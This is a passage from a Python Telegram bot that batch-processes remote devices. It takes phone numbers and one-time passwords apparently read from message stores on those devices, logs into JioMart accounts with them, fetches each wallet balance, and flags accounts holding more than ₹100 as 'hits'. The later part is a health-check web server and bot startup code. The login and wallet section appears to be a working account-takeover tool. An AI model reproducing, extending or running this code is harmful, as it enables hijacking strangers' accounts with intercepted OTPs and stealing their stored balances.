                            vres.error or "JioMart rejected OTP or set no session.",
                            phone=phone,
                            otp=otp,
                        ),
                    )
                    async with results_lock:
                        results.append({"ok": False})
                    return

                stages[pos] = "💸 Fetching wallet..."
                await update_dash()
                bres = await jm_fetch_balance(sess, vres.jwt)
                if not bres.ok:
                    stages[pos] = "❌ Wallet failed"
                    await update_dash()
                    await safe_send(
                        context,
                        chat_id,
                        multi_device_fail_card(
                            idx, total_count, url, dev_id,
                            bres.error or "Failed to fetch wallet balance.",
                            phone=phone,
                            otp=otp,
                        ),
                    )
                    async with results_lock:
                        results.append({"ok": False})
                    return

                stages[pos] = f"✅ ₹{bres.total:g}"
                await update_dash()
                if bres.wallet > 100:
                    hit_id = secrets.token_hex(4)
                    _, post_login_keys = await snapshot_msg_keys(url, dev_id, msg_path)
                    card = HitCardState(
                        hit_id=hit_id,
                        idx=idx,
                        total_count=total_count,
                        url=url,
                        dev_id=dev_id,
                        msg_path=msg_path,
                        phone=phone,
                        login_otp=otp,
                        wallet=bres.wallet,
                        promo=bres.promo,
                        total=bres.total,
                        login_skip_keys=post_login_keys,
                        login_ts=time.time(),
                    )
                    register_hit_card(card)
                    await safe_send(
                        context,
                        chat_id,
                        render_hit_card(card),
                        reply_markup=hit_card_kb(card),
                    )
                else:
                    await safe_send(
                        context,
                        chat_id,
                        multi_device_success_card(
                            idx, total_count, url, dev_id, phone, otp,
                            bres.wallet, bres.promo, bres.total,
                        ),
                    )
                async with results_lock:
                    results.append({
                        "ok": True,
                        "wallet": bres.wallet,
                        "promo": bres.promo,
                        "total": bres.total,
                    })
            finally:
                try:
                    sess.close()
                except Exception:
                    pass

    try:
        tasks = [
            asyncio.create_task(process_one(idx, url, dev_id))
            for idx, (url, dev_id) in enumerate(pairs, 1)
        ]
        await asyncio.gather(*tasks, return_exceptions=True)
    except Exception as exc:
        logger.exception("Batch scan unexpected error: %s", exc)
    finally:
        aborted = abort_event.is_set()
        elapsed = time.monotonic() - t0

        await safe_edit(
            dash_msg,
            _render_dashboard(pairs, stages, total_count, finished=True, aborted=aborted),
            reply_markup=None,
        )

        success_items = [r for r in results if r.get("ok")]
        fail_count = sum(1 for r in results if not r.get("ok"))
        sum_total = sum(r["total"] for r in success_items)
        sum_wallet = sum(r["wallet"] for r in success_items)
        sum_promo = sum(r["promo"] for r in success_items)

        summary = multi_summary_card(
            total_count=total_count,
            success_count=len(success_items),
            fail_count=fail_count,
            aborted=aborted,
            sum_total=sum_total,
            sum_wallet=sum_wallet,
            sum_promo=sum_promo,
            elapsed_secs=elapsed,
        )
        await safe_send(context, chat_id, summary, reply_markup=post_scan_kb("multi"))

        st.step = "idle"
        st.abort_event = None
        st.batch_task = None


def _render_dashboard(
    pairs: list[tuple[str, str]],
    stages: list[str],
    total_count: int,
    finished: bool = False,
    aborted: bool = False,
) -> str:
    if aborted:
        title = "🛑 <b>Batch Scan Aborted</b>"
    elif finished:
        title = "🏁 <b>Batch Scan Finished</b> ✅"
    else:
        title = f"🚀 <b>Scanning {total_count} Device(s)...</b> ⚡"

    lines = [title, "━━━━━━━━━━━━━━━━━━━━━━"]
    show_limit = 15
    for idx, ((_, dev_id), stage) in enumerate(zip(pairs[:show_limit], stages[:show_limit]), 1):
        lines.append(f"<b>{idx}.</b> {code(dev_id)} — {esc(stage)}")

    if total_count > show_limit:
        done_rest = sum(1 for s in stages[show_limit:] if s.startswith(("✅", "❌", "🛑", "⏰")))
        lines.append(f"<i>...and {total_count - show_limit} more ({done_rest} finished)</i>")

    return "\n".join(lines)


# ═══════════════════════════════════════════════════════════════
# 7. Health Check HTTP Server (Render + UptimeRobot)
# ═══════════════════════════════════════════════════════════════
_START_TIME: float = time.monotonic()
_HEALTH_RUNNER: Optional[web.AppRunner] = None
_BOT_USERNAME: str = "jiomart_bot"


async def _health_handler(request: web.Request) -> web.Response:
    uptime = round(time.monotonic() - _START_TIME, 1)
    if request.method == "HEAD":
        return web.Response(status=200)
    return web.json_response(
        {
            "status": "ok",
            "bot": f"@{_BOT_USERNAME}",
            "uptime_secs": uptime,
        },
        status=200,
    )


async def start_health_server(bot_username: str) -> None:
    global _HEALTH_RUNNER, _BOT_USERNAME
    _BOT_USERNAME = bot_username or "jiomart_bot"
    port_env = os.getenv("PORT")
    port = int(port_env) if port_env else 10000

    web_app = web.Application()
    for path in ("/", "/health", "/ping"):
        web_app.router.add_get(path, _health_handler)

    runner = web.AppRunner(web_app, access_log=None)
    await runner.setup()
    site = web.TCPSite(runner, host="0.0.0.0", port=port)
    try:
        await site.start()
        _HEALTH_RUNNER = runner
        logger.info("Health server listening on http://0.0.0.0:%s/health", port)
    except OSError as exc:
        await runner.cleanup()
        if port_env:
            raise
        logger.warning("Local health port %s busy (%s); continuing without HTTP server.", port, exc)


async def stop_health_server() -> None:
    global _HEALTH_RUNNER
    if _HEALTH_RUNNER is not None:
        try:
            await _HEALTH_RUNNER.cleanup()
        except Exception:
            pass
        _HEALTH_RUNNER = None


# ═══════════════════════════════════════════════════════════════
# 8. Application Bootstrap
# ═══════════════════════════════════════════════════════════════
async def post_init(application: Application) -> None:
    await application.bot.set_my_commands([
        BotCommand("start", "Open main menu"),
        BotCommand("help", "Show input format & guide"),
        BotCommand("cancel", "Abort active scan or operation"),
    ])
    me = await application.bot.get_me()
    logger.info("Bot started as @%s (id=%s)", me.username, me.id)
    await start_health_server(me.username)


async def post_shutdown(application: Application) -> None:
    await stop_health_server()
    await fb_close()
    logger.info("Clean shutdown complete.")


async def on_error(update: object, context: ContextTypes.DEFAULT_TYPE) -> None:
    logger.exception("Unhandled exception while processing update: %s", context.error)


def main() -> None:
    if not BOT_TOKEN or ":" not in BOT_TOKEN:
        print("Error: Valid BOT_TOKEN is not configured.", file=sys.stderr)
        sys.exit(1)

    app = (
        Application.builder()
        .token(BOT_TOKEN)
        .concurrent_updates(True)
        .post_init(post_init)
        .post_shutdown(post_shutdown)
        .build()
    )

    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("help", cmd_help))
    app.add_handler(CommandHandler("cancel", cmd_cancel))
    app.add_handler(CallbackQueryHandler(on_callback))
    app.add_handler(MessageHandler(filters.Document.TXT, on_document_message))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text_message))
    app.add_error_handler(on_error)

    logger.info("Starting polling...")
    app.run_polling(allowed_updates=Update.ALL_TYPES, drop_pending_updates=True)


if __name__ == "__main__":
    main()
